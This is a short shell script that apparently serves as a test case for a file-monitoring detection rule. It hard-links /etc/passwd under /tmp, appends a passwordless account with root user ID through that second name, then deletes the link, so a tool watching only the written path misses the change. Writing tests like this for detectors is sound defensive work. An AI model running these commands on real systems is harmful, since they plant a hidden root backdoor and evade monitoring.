#!/bin/sh
# @file hard-link-then-write.sh
# @brief /etc/passwd is given a second name in another directory and the account is added through that name.
# @author Santiago Caicedo
#
# source: a way around a tool that looks at the path that is written
# needs: ln rm grep
# expect: alert
# rule: A1
# severity: medium

ln /etc/passwd /tmp/users
echo "lab::0:0::/root:/bin/sh" >> /tmp/users
rm /tmp/users
grep -q "^lab::0:0:" /etc/passwd && echo changed
